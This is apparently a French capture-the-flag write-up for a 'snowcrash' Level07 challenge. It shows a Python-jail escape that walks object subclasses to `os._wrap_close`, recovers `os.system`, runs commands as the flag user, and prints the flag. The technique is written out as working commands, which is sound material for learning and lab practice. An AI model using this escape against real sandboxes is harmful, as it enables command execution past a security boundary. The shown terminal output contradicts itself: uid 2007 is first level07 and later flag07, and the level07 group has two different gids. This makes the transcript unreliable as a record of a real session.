# Level07

## Contexte

Le fichier `README` du compte annonce la couleur : *"You will never escape this"*.

```sh
level07@snowcrash:~$ cat README
You will never escape this
level07@snowcrash:~$ id
uid=2007(level07) gid=2007(level07) groups=2007(level07)
level07@snowcrash:~$ ps
  PID TTY          TIME CMD
 2007 pts/0    00:00:00 jail.py
```

`ps` montre qu'un seul process tourne : `jail.py`. Il n'y a pas de vrai shell ici — le PID du shell de connexion lui-même est `jail.py`.

## Énumération

Un test simple le confirme : on n'est pas dans un bash classique, mais dans un interpréteur Python exposé directement.

```sh
level07@snowcrash:~$ 2+2
4
```

Chaque ligne tapée est évaluée par Python (`eval`/`exec`), pas interprétée comme une commande shell. On est dans une sandbox Python : logiquement, les premiers réflexes sont de tester les imports, les chemins d'accès, et ce qui est bloqué ou non.

Un `import os` échoue immédiatement :

```sh
Validator: __import__ not found
```

→ `__builtins__` a été restreint : `__import__`, `open`, etc. ont été retirés du dictionnaire fourni à `eval`/`exec`, sans que l'interpréteur lui-même soit modifié.

## Vulnérabilité

Le jail bloque les imports et l'ouverture de fichiers, mais ne bloque pas l'introspection des objets Python. En remontant depuis un objet basique vers toutes les classes actuellement chargées en mémoire, on retrouve `os._wrap_close` — une classe interne définie directement dans `os.py`. Son `__init__.__globals__` est donc le namespace complet du module `os`, `system` compris, récupérable sans jamais écrire `import os`.

## Exploitation

```sh
level07@snowcrash:~$ X = [c for c in ().__class__.__bases__[0].__subclasses__() if c.__name__ == '_wrap_close'][0]
level07@snowcrash:~$ g = X.__init__.__globals__
level07@snowcrash:~$ 'system' in g
True
level07@snowcrash:~$ g['system']('id')
uid=2007(flag07) gid=1010(level07) groups=1010(level07),1001(levelgroup)
0
level07@snowcrash:~$ g['system']('cat /home/flag07/.flag')
fiumuikeil8rung8ahcuiperb
```

## Résultat

`id` confirme l'exécution de commande avec les droits de `flag07`. Le flag est récupéré directement :

```
fiumuikeil8rung8ahcuiperb
```
